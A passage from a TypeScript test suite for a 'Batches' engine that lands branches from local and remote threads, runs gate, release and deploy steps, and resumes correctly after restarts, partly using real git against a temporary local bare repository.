    expect(out.text).toBe('passed on h2bbbbbbbb in 1m 12s (the gate went again once: master moved after it), release-277 tagged')
    // The first gate judged h1 and tagged nothing; the second judged h2, and the release tagged that.
    expect(w.runs.map((r) => [r.step, r.expect])).toEqual([['gate', undefined], ['gate', undefined], ['release', 'h2bbbbbbbbbb']])
  })

  it('master that keeps moving from outside the queue: after two more rounds nothing is tagged, and the report says so', async () => {
    const w = world()
    let n = 0
    let head = ''
    // Every read of master is a new commit: nothing the queue holds back can explain it.
    const b = w.make({
      revParse: async (_cwd, ref) => {
        if (ref === 'HEAD') return head
        head = `h${++n}`.padEnd(12, 'c')
        return head
      }
    })
    b.landed(w.landed('a'))
    const out = await gateAndReport(w, b)
    expect(out.status).toBe('failed')
    expect(out.text).toBe(
      'passed on h5cccccccc in 1m 12s (the gate went again twice: master moved after it), but master moved after it 3 times running (now h6cccccccc): a commit came in from outside the queue (a push from another host, or one made by hand) that the gate did not judge, so nothing was tagged. Call batch_gate again.'
    )
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'gate', 'gate'])
    expect(steps(b.get('m')).release).toEqual(['pending', ''])
  })

  it("a thread on another host landed: batch_gate takes origin's head first and names the head it gated; a fetch that fails runs nothing", async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'running' })])
    const order: string[] = []
    const b = w.make({
      remote,
      fetchFastForward: async (cwd, target) => (order.push(`fetch ${cwd}@${target}`), { sha: 'feedface00000000', merged: true, pushed: false }),
      runGate: async (o) => (order.push(o.step), { ok: true, log: o.step === 'gate' ? '✓ ok' : 'released v277 (tag release-277, package.json 1.0.277)', ms: 1000, exitCode: 0 })
    })
    b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'far', target: 'master', subjects: ['x1: far'], sha: 'feedface' })
    const out = await gateAndReport(w, b)
    expect(order).toEqual(['fetch /repo@master', 'gate', 'release'])
    expect(out.text).toBe('passed on c0ffee0000 in 1s, release-277 tagged')
    const w2 = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const ran: string[] = []
    const b2 = w2.make({
      remote: fakeRemote([far('x1', { status: 'running' })]),
      fetchFastForward: async () => {
        throw new Error('not a fast-forward')
      },
      runGate: async (o) => (ran.push(o.step), { ok: true, log: '', ms: 1, exitCode: 0 })
    })
    b2.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'far', target: 'master', subjects: ['x1: far'], sha: 'feedface' })
    const red = await gateAndReport(w2, b2)
    expect(ran).toEqual([])
    expect(red.status).toBe('failed')
    expect(red.text).toBe('nothing ran: /repo could not be brought up to origin/master, which holds what a thread on another host landed: not a fast-forward. Put that right, then call batch_gate again.')
  })

  it('a batch_gate run lost to a restart is told to call batch_gate again, not to set the rules', async () => {
    const w = world()
    let hang = (): void => {}
    const b = w.make({ runGate: () => new Promise((r) => (hang = () => r({ ok: true, log: '', ms: 1, exitCode: 0 }))) })
    b.landed(w.landed('a'))
    await b.gate(w.sessions.get('m')!)
    await until(() => steps(b.get('m')).gate[1] === 'running')
    b.dispose()
    hang()
    const b2 = w.make()
    await b2.resumeAfterBoot()
    const told = w.reports.at(-1)!
    expect(told.status).toBe('failed')
    expect(told.text).toContain('It was your batch_gate run: call batch_gate again.')
    expect(told.text).not.toContain('batch_rules')
  })
})

describe('Batches: what a restart leaves owed (R1-O8, R1-S10)', () => {
  it('the deploy passed and the restart came before the steps after it were done: the new process runs what is left, once, and tells the end once', async () => {
    // The project names no branch, so the steps after the deploy read the checkout's first: the restart lands there.
    const run = async (cut: 'before-smoke' | 'during-archive') => {
      const w = world()
      const registry = { ...w.registry, getProject: (id: string) => ({ ...w.registry.getProject(id)!, branch: null }) }
      let hang = false
      const archiving = { ...registry, setArchived: (id: string, a: boolean) => (hang ? new Promise<void>(() => {}) : w.registry.setArchived!(id, a)) }
      const smokes: string[] = []
      const shellRun: BatchesDeps['shell'] = (cmd, cwd, onLine) => (smokes.push(cmd), sh(cmd, cwd, onLine))
      const b = w.make({ shell: shellRun, registry: archiving })
      b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy, shell('smoke', 'echo smoke ok')], then: 'archive-children' })
      w.set('b', { status: 'idle' })
      b.landed(w.landed('a'))
      await until(() => w.deploy.requested.length === 1)
      if (cut === 'during-archive') hang = true
      w.deploy.exit(0)
      if (cut === 'before-smoke') b.dispose()
      else await until(() => steps(b.get('m')).smoke[0] === 'passed')
      await flush()
      b.dispose()
      hang = false
      const b2 = w.make({ shell: shellRun, registry })
      await b2.resumeAfterBoot()
      await until(() => w.reports.some((r) => r.text.includes('The batch is done')))
      expect(steps(b2.get('m')).smoke[0]).toBe('passed')
      expect(smokes).toHaveLength(1)
      expect(w.sessions.get('a')?.archived).toBe(true)
      // A third boot owes nothing: no second run, no second report.
      const b3 = w.make({ shell: shellRun, registry })
      await b3.resumeAfterBoot()
      await flush()
      expect(w.reports.filter((r) => r.text.includes('The batch is done'))).toHaveLength(1)
      expect(smokes).toHaveLength(1)
    }
    await run('before-smoke')
    await run('during-archive')
  })

  it('a stored outage holds through a restart that follows a deploy: a review while the deploy runs keeps the block, and the deploy exit reads the host at once', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.deploy], then: 'notify' },
        steps: [
          { id: 'land', status: 'passed', detail: '1 of 2 landed', at: 1, log: [] },
          { id: 'gate', status: 'passed', detail: '', at: 1, log: [] },
          { id: 'release', status: 'passed', detail: '', at: 1, log: [] },
          { id: 'deploy', status: 'running', detail: 'master requested', at: 1, log: [] }
        ],
        landed: ['a'],
        armed: false,
        ranChildren: ['a', `${MACID}:x1`],
        deployRef: 'master',
        blocked: { sessionId: `${MACID}:x1`, why: 'unreachable', environmentId: MACID }
      })
    )
    w.deploy.set({ phase: 'running', target: 'master' })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote })
    await b.resumeAfterBoot()
    expect(b.checkHosts()).toEqual(['m'])
    await flush()
    await b.review('m')
    expect(b.get('m').blocked?.why).toBe('unreachable')
    w.deploy.exit(0)
    await until(() => b.get('m').blocked === null)
  })
})

describe('Batches: the end archives what is at rest now (R1-O5) and lands far holds first (R1-O9)', () => {
  it('a thread that starts again while an earlier one is archived is read afresh and kept; the report counts what was archived', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', createdAt: 2 }), meta('b', { masterId: 'm', createdAt: 3 })] })
    const registry = { ...w.registry }
    const b = w.make({
      registry: {
        ...registry,
        setArchived: async (id, archived) => {
          await registry.setArchived!(id, archived)
          // His message reaches b while a is archived.
          if (id === 'a') w.sessions.set('b', { ...w.sessions.get('b')!, status: 'running' })
        }
      }
    })
    b.setRules('m', { then: 'archive-children' })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.sessions.get('a')?.archived).toBe(true)
    expect(w.sessions.get('b')?.archived).toBe(false)
    expect(w.reports.at(-1)?.text).toContain('The one done thread is archived.')
  })

  it('far threads: their hosts are read right before the archive; one the read finds working stays, each is archived alone and only while still at rest', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('y1', { status: 'done' }), far('y2', { status: 'idle' })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.setRules('m', { then: 'archive-children' })
    b.landed(w.landed('a'))
    let reads = 0
    remote.onRefresh = () => {
      // The second read is the archive's: y2 started again during the end.
      if (++reads === 2) remote.records[1].status = 'running'
    }
    await b.review('m')
    expect(reads).toBe(2)
    expect(remote.acts).toEqual([{ action: 'archive', ids: [`${MACID}:y1`], opts: { atRest: true } }])
    expect(w.reports.at(-1)?.text).toContain('The 2 done threads are archived.')
  })

  it('all at once: a branch another host pushed lands first, while the target is where it was checked; this host\'s own follow', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const order: string[] = []
    const b = w.make({
      remote: fakeRemote([far('x1', { status: 'idle' })]),
      mergeFromOrigin: async (_cwd, branch) => (order.push(`origin ${branch}`), { sha: 'beef000000000000', merged: true, pushed: true }),
      merge: async (_cwd, branch) => (order.push(`here ${branch}`), { sha: 'abcd000000000000', merged: true, pushed: true }),
      fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false })
    })
    b.setRules('m', { land: 'all-at-once' })
    b.hold(w.sessions.get('a')!, { cwd: '/wt-a', branch: 'near', target: 'master', push: true, subjects: ['a: near'], head: 'c0ffee0000000000000000000000000000000000' })
    b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'ask', branch: 'far-branch', target: 'master', subjects: ['x1: far'], sha: 'beef000000000000000000000000000000000000' })
    await b.review('m')
    expect(order).toEqual(['origin far-branch', 'here near'])
  })
})

describe('Batches: a deploy is followed by its own id (R1-S4)', () => {
  const deployRow = (extra: Record<string, unknown> = {}) =>
    JSON.stringify({
      masterId: 'm',
      rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.deploy], then: 'notify' },
      steps: [
        { id: 'land', status: 'passed', detail: '1 of 1 landed', at: 1, log: [] },
        { id: 'gate', status: 'passed', detail: '', at: 1, log: [] },
        { id: 'release', status: 'passed', detail: '', at: 1, log: [] },
        { id: 'deploy', status: 'running', detail: 'master requested', at: 1, log: [] }
      ],
      landed: ['a'],
      armed: false,
      ranChildren: ['a', 'b'],
      deployRef: 'master',
      deployId: 'mine',
      ...extra
    })

  it('the deploy carries its id; a status of another deploy of the same ref never passes it: the step says its outcome is not known', async () => {
    const w = world()
    const ids: (string | undefined)[] = []
    const b = w.make({ deploy: { ...w.deploy, deploy: (ref: string, id?: string) => (ids.push(id), w.deploy.deploy(ref, id)) } })
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await until(() => w.deploy.requested.length === 1)
    await flush()
    expect(ids[0]).toMatch(/^[0-9a-f-]{36}$/)
    // An earlier deploy of master, done green: not this one.
    w.deploy.emit({ phase: 'done', exit: 0, target: 'master', id: 'an-earlier-one' })
    await flush()
    expect(steps(b.get('m')).deploy).toEqual(['failed', 'its outcome is not known here'])
    expect(w.reports.at(-1)?.text).toContain('The box deploy of master cannot be followed: the box reports another deploy since (master, ended with exit 0)')
    expect(w.reports.some((r) => r.text.includes('The batch is done'))).toBe(false)
  })

  it("a restart between the row's write and the trigger: the box shows an older deploy done, and the step is not passed on it", async () => {
    const w = world()
    w.store.setSetting('batch:m', deployRow())
    w.deploy.set({ phase: 'done', exit: 0, target: 'master', id: 'older' })
    const b = w.make()
    await b.resumeAfterBoot()
    await flush()
    expect(steps(b.get('m')).deploy).toEqual(['failed', 'its outcome is not known here'])
    expect(b.get('m').finishedAt).toBeNull()
  })

  it("its own end closes it, and a failure's last line comes from the box when the stream was missed", async () => {
    const w = world()
    w.store.setSetting('batch:m', deployRow())
    w.deploy.set({ phase: 'done', exit: 3, target: 'master', id: 'mine', last: 'ERROR: build failed at bundle' } as Partial<DeployStatus>)
    const b = w.make()
    await b.resumeAfterBoot()
    await flush()
    expect(steps(b.get('m')).deploy).toEqual(['failed', 'exit 3'])
    expect(w.reports.at(-1)?.text).toContain('The box deploy of master FAILED (exit 3): ERROR: build failed at bundle')
  })

  it('a host that names no id (older) is followed as before: its exit closes the step', async () => {
    const w = world()
    w.store.setSetting('batch:m', deployRow())
    w.deploy.set({ phase: 'done', exit: 0, target: 'master' })
    const b = w.make()
    await b.resumeAfterBoot()
    await flush()
    expect(steps(b.get('m')).deploy[0]).toBe('passed')
  })

  it('deploy_watch: a watch whose deploy ended unseen is not told the outcome of the one after it', async () => {
    const w = world()
    w.deploy.set({ phase: 'running', target: 'v1.0.300', id: 'A' })
    const b = w.make()
    await b.deployWatchTool(w.sessions.get('m')!)
    // A ended while this host could not see it; B ran and passed.
    w.deploy.emit({ phase: 'done', exit: 0, target: 'v1.0.301', id: 'B' })
    await flush()
    const told = w.reports.at(-1)!
    expect(told.status).toBe('failed')
    expect(told.text).toContain('The box deploy of v1.0.300 cannot be followed: the box reports another deploy since (v1.0.301, ended)')
    expect(told.text).not.toContain('passed')
  })

  it("deploy_watch: the report is parked before the row's watch is cleared, so a restart between cannot lose it", async () => {
    const w = world()
    w.deploy.set({ phase: 'running', target: 'master', id: 'A' })
    const order: string[] = []
    const store = {
      ...w.store,
      setSetting: (k: string, v: string | null) => {
        if (k === 'batch:m' && v && JSON.parse(v).deployWatch === null && order.at(-1) !== 'cleared') order.push(w.reports.length ? 'cleared after the report' : 'cleared before the report')
        w.store.setSetting(k, v)
      }
    }
    const b = w.make({ store })
    await b.deployWatchTool(w.sessions.get('m')!)
    w.deploy.exit(0)
    await flush()
    expect(w.reports.at(-1)?.text).toContain('The box deploy of master passed')
    expect(order[0]).toBe('cleared after the report')
  })
})

describe('Batches: a far thread still landing (R1-O4), and a host gone for good (R1-O6)', () => {
  it('a far thread idle on its host with its landing still running there is not done: the end waits, the minute watch reads it again, and the end runs once it has landed', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle', landing: true })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.runs).toEqual([])
    expect(b.get('m').done).toEqual(['a'])
    expect(b.checkHosts()).toEqual(['m'])
    remote.records[0].landing = false
    await until(() => w.runs.length === 2)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it("a far thread whose host is out of reach for good: the block's words name the way out, and archive_threads takes it out of the batch, so the end runs", async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    remote.down([MACID])
    const b = w.make({ remote })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(b.get('m').blocked?.why).toBe('unreachable')
    expect(w.reports.at(-1)?.text).toContain('If that host is gone for good, take the thread out with archive_threads: it leaves the batch here, and is archived on its host once that host answers.')
    const said = await b.archiveTool(w.sessions.get('m')!, { threadIds: [`${MACID}:x1`] })
    expect(said).toBe('Out of your batch, its host out of reach: "Far x1". It stays on that host, and is archived there once it answers.')
    await until(() => w.runs.length === 2)
    expect(b.get('m').blocked).toBeNull()
  })
})

describe('Batches: the landing half\'s seams (R1-S3 withdraw, R1-S9 close, R1-O12 rebased) and a far thread that resumes itself', () => {
  const SHA = 'beef000000000000000000000000000000000000'
  const ask = (extra: Record<string, unknown> = {}) => ({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'ask' as const, branch: 'far-branch', target: 'master', subjects: ['x1: far'], sha: SHA, ...extra })

  it('a withdraw of a hold the end has not begun to merge drops it, records nothing, and answers not held', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const b = w.make({ remote: fakeRemote([far('x1', { status: 'running' })]) })
    b.setRules('m', { land: 'all-at-once' })
    expect(b.remoteLanding(ask())).toEqual({ hold: true })
    // Another commit's withdraw is not this hold's.
    expect(b.remoteLanding(ask({ withdraw: true, sha: 'other' }))).toEqual({ hold: true })
    expect(b.remoteLanding(ask({ withdraw: true }))).toEqual({ hold: false })
    expect(b.get('m').held).toEqual([])
    expect(b.get('m').landed).toEqual([])
    expect(b.get('m').steps[0].log.at(-1)).toContain('far-branch let go of: its thread on Landon Mac was stopped')
  })

  it('a withdraw that comes once the end has begun to merge the hold is too late: the hold stands', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    let merge = (): void => {}
    const b = w.make({
      remote: fakeRemote([far('x1', { status: 'idle' })]),
      fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }),
      mergeFromOrigin: () => new Promise((r) => (merge = () => r({ sha: SHA, merged: true, pushed: true })))
    })
    b.setRules('m', { land: 'all-at-once' })
    b.remoteLanding(ask())
    b.landed(w.landed('a'))
    const end = b.review('m')
    await until(() => b.get('m').steps[0].progress?.label === 'far-branch')
    expect(b.remoteLanding(ask({ withdraw: true }))).toEqual({ hold: true })
    merge()
    await end
    expect(b.get('m').landed).toContain(`${MACID}:x1`)
  })

  it("the far merge carries the engine's close signal, and a close while origin is fetched starts no gate", async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    let signal: AbortSignal | undefined
    const b = w.make({
      remote: fakeRemote([far('x1', { status: 'idle' })]),
      fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }),
      mergeFromOrigin: async (_c, _b, _t, push, _e, s) => ((signal = s), { sha: SHA, merged: true, pushed: push })
    })
    b.setRules('m', { land: 'all-at-once' })
    b.remoteLanding(ask())
    await b.review('m')
    expect(signal).toBeInstanceOf(AbortSignal)
    expect(signal!.aborted).toBe(false)
    b.dispose()
    expect(signal!.aborted).toBe(true)
    // As-they-finish with a far landing: the close comes while origin is fetched.
    const w2 = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    let fetched: (() => void) | null = null
    const b2 = w2.make({
      remote: fakeRemote([far('x1', { status: 'idle' })]),
      fetchFastForward: () => new Promise((r) => (fetched = () => r({ sha: 'x', merged: false, pushed: false })))
    })
    b2.remoteLanding({ ...ask(), phase: 'landed' })
    const end = b2.review('m')
    await until(() => fetched !== null)
    b2.dispose()
    fetched!()
    await end
    expect(w2.runs).toEqual([])
  })

  it('a held branch the end rebased, cut short by a restart before its step passed: the hold keeps the rebased commit, and the next pass is given it', async () => {
    const w = world()
    const given: (string | undefined)[] = []
    const b = w.make({
      landHeld: (_thread, hold, opts) => {
        given.push(hold.rebased)
        opts.rebased('feed000000000000000000000000000000000000')
        return new Promise(() => {})
      }
    })
    b.setRules('m', { land: 'all-at-once' })
    w.set('b', { status: 'idle' })
    b.hold(w.sessions.get('a')!, { cwd: '/wt-a', branch: 'near', target: 'master', push: true, subjects: ['a: near'], head: 'c0ffee0000000000000000000000000000000000' })
    void b.review('m')
    await until(() => given.length === 1)
    b.dispose()
    const b2 = w.make({
      landHeld: async (_thread, hold) => (given.push(hold.rebased), { sha: hold.rebased!, merged: true, pushed: true, rebased: true })
    })
    await b2.resumeAfterBoot()
    await until(() => given.length === 2)
    expect(given).toEqual([undefined, 'feed000000000000000000000000000000000000'])
  })

  it("a far thread idle on a usage limit its host resumes by itself (`resumes`) is not done: the end waits", async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle', resumes: true })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.runs).toEqual([])
    remote.records[0].resumes = false
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })
})

describe('Batches: a held branch whose thread left the batch (R2-S1)', () => {
  const SHA = 'beef000000000000000000000000000000000000'
  const setup = () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const fromOrigin: string[] = []
    const b = w.make({
      remote,
      mergeFromOrigin: async (_cwd, branch) => (fromOrigin.push(branch), { sha: SHA, merged: true, pushed: true }),
      fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false })
    })
    b.setRules('m', { land: 'all-at-once' })
    expect(b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'ask', branch: 'far-branch', target: 'master', subjects: ['x1: far'], sha: SHA })).toEqual({ hold: true })
    expect(b.hold(w.sessions.get('a')!, { cwd: '/wt-a', branch: 'near', target: 'master', push: true, subjects: ['a: near'], head: 'c0ffee0000000000000000000000000000000000' })).toContain('HELD')
    return { w, remote, fromOrigin, b }
  }

  it('taken out with archive_threads while its host is out of reach: its hold goes with it, and the end merges only the member left', async () => {
    const { w, remote, fromOrigin, b } = setup()
    remote.down([MACID])
    await b.archiveTool(w.sessions.get('m')!, { threadIds: [`${MACID}:x1`] })
    expect(b.get('m').held).toEqual(['a'])
    await until(() => w.runs.length === 2)
    expect(fromOrigin).toEqual([])
    expect(w.merges.map((m) => m.branch)).toEqual(['near'])
    expect(b.get('m').landed).toEqual(['a'])
    expect(b.get('m').steps[0].log).toContain('far-branch: its thread left the batch, so its held branch does not land')
  })

  it('Archive done leaves a thread whose branch the batch holds, and one he archives himself still lands at the end (R3-O1)', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', createdAt: 2, status: 'idle' }), meta('b', { masterId: 'm', createdAt: 3, status: 'running' })] })
    w.registry.hasCompletedTurn = () => true
    const b = w.make()
    b.setRules('m', { land: 'all-at-once' })
    expect(b.hold(w.sessions.get('a')!, { cwd: '/wt-a', branch: 'near', target: 'master', push: true, subjects: ['a: near'], head: 'c0ffee0000000000000000000000000000000000' })).toContain('HELD')
    // Held and idle, it was told its work is recorded: it is no "done" thread to tidy away.
    expect(b.get('m').done).toEqual([])
    expect(await b.archive('m', 'done')).toEqual({ attempted: [], succeeded: [], failed: [] })
    expect(await b.archiveTool(w.sessions.get('m')!, { which: 'done' })).toContain('Nothing to archive')
    expect(w.sessions.get('a')?.archived).toBeFalsy()
    expect(b.get('m').held).toEqual(['a'])
    // He archives it from the rail: it still names this master, and its branch still lands.
    await w.registry.setArchived!('a', true)
    w.set('b', { status: 'idle' })
    await b.review('m')
    expect(w.merges.map((m) => m.branch)).toEqual(['near'])
    expect(b.get('m').landed).toEqual(['a'])
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it("a branch another host held merges in a turn of its own at the queue, like any landing: never under another batch's gate or release", async () => {
    const w = world({ children: [meta('m')] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const queue = new GateQueue()
    const during: string[][] = []
    const b = w.make({
      remote,
      queue,
      mergeFromOrigin: async () => (during.push(queue.labels), { sha: SHA, merged: true, pushed: true }),
      fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false })
    })
    b.setRules('m', { land: 'all-at-once' })
    expect(b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'ask', branch: 'far-branch', target: 'master', subjects: ['x1: far'], sha: SHA })).toEqual({ hold: true })
    await until(() => during.length === 1)
    expect(during[0][0]).toBe('land far-branch')
  })

  it('gone from the batch some other way before the end: the end reads the batch again and leaves its hold out', async () => {
    const { w, remote, fromOrigin, b } = setup()
    // Its record left the batch here (its host said it is gone), with no call through the batch.
    delete remote.records[0].masterId
    await b.review('m')
    expect(fromOrigin).toEqual([])
    expect(w.merges.map((m) => m.branch)).toEqual(['near'])
    expect(b.get('m').held).toEqual([])
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })
})

describe('Batches: the steps run on the commit they name, in a checkout others share (R2-S4, R2-S5)', () => {
  const genv = { ...process.env, GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@t', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@t' }
  const roots: string[] = []
  afterEach(() => roots.splice(0).forEach((r) => rmSync(r, { recursive: true, force: true })))
  /** a bare origin and the project checkout on master; the engine's git reads go to it, whatever cwd it names */
  const scratch = () => {
    const root = mkdtempSync(join(tmpdir(), 'tc-batch-git-'))
    roots.push(root)
    const git = (cwd: string, ...args: string[]): string => execFileSync('git', ['-C', cwd, ...args], { encoding: 'utf8', env: genv }).trim()
    const origin = join(root, 'origin.git')
    const dir = join(root, 'repo')
    git(root, 'init', '-q', '--bare', '-b', 'master', origin)
    git(root, 'clone', '-q', origin, dir)
    git(dir, 'checkout', '-q', '-b', 'master')
    writeFileSync(join(dir, 'a.txt'), 'one\n')
    git(dir, 'add', '.')
    git(dir, 'commit', '-q', '-m', 'init')
    git(dir, 'push', '-q', '-u', 'origin', 'master')
    const reads: Partial<BatchesDeps> = {
      branchOf: () => realBranchOf(dir),
      revParse: (_cwd, ref) => realRevParse(dir, ref),
      fetchFastForward: (_cwd, target, signal) => realFetch(dir, target, signal),
      missingFrom: (_cwd, ref, commits) => realMissing(dir, ref, commits)
    }
    return { dir, git, reads }
  }
  /** batch_gate and its report, waiting on real git */
  const gateReport = async (w: ReturnType<typeof world>, b: Batches, args: { release?: boolean } = {}) => {
    const n = w.reports.length
    await b.gate(w.sessions.get('m')!, args)
    await until(() => w.reports.length > n)
    const r = w.reports.at(-1)!
    return { status: r.status, text: r.text.replace(/^<batch-report>\nbatch_gate: |\n<\/batch-report>$/g, '') }
  }

  it('a far landing its host never pushed (push: false there): origin is taken in, the commit is not in it, and nothing runs', async () => {
    const { reads } = scratch()
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const b = w.make({ ...reads, remote: fakeRemote([far('x1', { status: 'idle' })]) })
    const C = 'c'.repeat(40)
    b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'far', target: 'master', subjects: ['x1: far'], sha: C })
    const out = await gateReport(w, b)
    expect(w.runs).toEqual([])
    expect(out.status).toBe('failed')
    expect(out.text).toContain(`far landed on Landon Mac as ${C.slice(0, 10)}, and master here does not hold it after taking origin's: it landed on its host only. Push master there`)
  })

  it('a far landing origin has: taken in, and the gate names that head', async () => {
    const { dir, git, reads } = scratch()
    const other = join(dir, '..', 'other')
    git(join(dir, '..'), 'clone', '-q', join(dir, '..', 'origin.git'), other)
    writeFileSync(join(other, 'far.txt'), 'far\n')
    git(other, 'add', '.')
    git(other, 'commit', '-q', '-m', 'far')
    git(other, 'push', '-q', 'origin', 'master')
    const C = git(other, 'rev-parse', 'HEAD')
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const b = w.make({ ...reads, remote: fakeRemote([far('x1', { status: 'idle' })]) })
    b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'far', target: 'master', subjects: ['x1: far'], sha: C })
    const out = await gateReport(w, b, { release: false })
    expect(out.status).toBe('done')
    expect(out.text).toContain(`passed on ${C.slice(0, 10)}`)
    expect(git(dir, 'rev-parse', 'master')).toBe(C)
  })

  it('a checkout switched while batch_gate waited in the queue: nothing runs, and the report says where it is', async () => {
    const { dir, git, reads } = scratch()
    const queue = new GateQueue()
    let free!: () => void
    void queue.run('another job', () => new Promise<void>((r) => (free = r)), undefined, undefined, undefined, undefined, { line: await lineOf('/repo') })
    const w = world()
    const b = w.make({ ...reads, queue })
    b.landed(w.landed('a'))
    const asked = gateReport(w, b)
    await flush()
    git(dir, 'checkout', '-q', '-b', 'elsewhere')
    free()
    const out = await asked
    expect(w.runs).toEqual([])
    expect(out.status).toBe('failed')
    expect(out.text).toBe('nothing ran: the checkout at /repo is on elsewhere, not master. Put it back on master, then call batch_gate again.')
  })

  it('a checkout switched while the gate ran: no pass, and no release; the release names the head the gate judged', async () => {
    const { dir, git, reads } = scratch()
    const head = git(dir, 'rev-parse', 'HEAD')
    const w = world()
    let move = true
    w.setOutcome((o) => {
      if (o.step === 'gate' && move) git(dir, 'checkout', '-q', '-b', 'elsewhere')
      return {}
    })
    const b = w.make(reads)
    b.landed(w.landed('a'))
    const out = await gateReport(w, b)
    expect(w.runs.map((r) => r.step)).toEqual(['gate'])
    expect(out.text).toBe(`no pass: the checkout at /repo left master at ${head.slice(0, 10)} while the gate ran (it is on elsewhere at ${head.slice(0, 10)}). Put it back on master, then call batch_gate again.`)
    // Back on master: the gate passes and the release is bound to the head it judged.
    git(dir, 'checkout', '-q', 'master')
    move = false
    const again = await gateReport(w, b)
    expect(again.status).toBe('done')
    expect(w.runs.map((r) => [r.step, r.expect])).toEqual([['gate', undefined], ['gate', undefined], ['release', head]])
  })
})

describe('Batches: the host closing under the end\'s held merges (R2-O1)', () => {
  it('a landing stopped by the close is no failed merge: nothing is told, the land step stays running, and the next boot lands them', async () => {
    const C = (n: number) => String(n).repeat(40)
    const holdOf = (id: string, n: number) => ({ cwd: `/wt-${id}`, branch: `feat-${id}`, target: 'master', push: true, subjects: [`${id}: did it`], head: C(n) })
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' }), meta('b', { masterId: 'm' })] })
    const tried: string[] = []
    // MergeReviews closed first (index.ts), the engine still live for a moment: each held landing is refused as shutting down.
    const b = w.make({ landHeld: async (_t, h) => (tried.push(h.branch), Promise.reject(new ShuttingDownFor(`this host is shutting down, so the landing of ${h.branch} stopped where it stood`))) })
    b.setRules('m', { land: 'all-at-once' })
    b.hold(w.sessions.get('a')!, holdOf('a', 1))
    b.hold(w.sessions.get('b')!, holdOf('b', 2))
    await b.review('m')
    expect(tried).toEqual(['feat-a'])
    expect(w.reports).toEqual([])
    expect(steps(b.get('m')).land[0]).toBe('running')
    expect(b.get('m').held).toEqual(['a', 'b'])
    b.dispose()
    // The next boot: the end runs again over the same holds.
    const landed: string[] = []
    const b2 = w.make({ landHeld: async (_t, h) => (landed.push(h.branch), { sha: h.head, merged: true, pushed: true, rebased: false }) })
    await b2.resumeAfterBoot()
    await until(() => w.runs.length === 2)
    expect(landed).toEqual(['feat-a', 'feat-b'])
    expect(b2.get('m').landed).toEqual(['a', 'b'])
  })
})
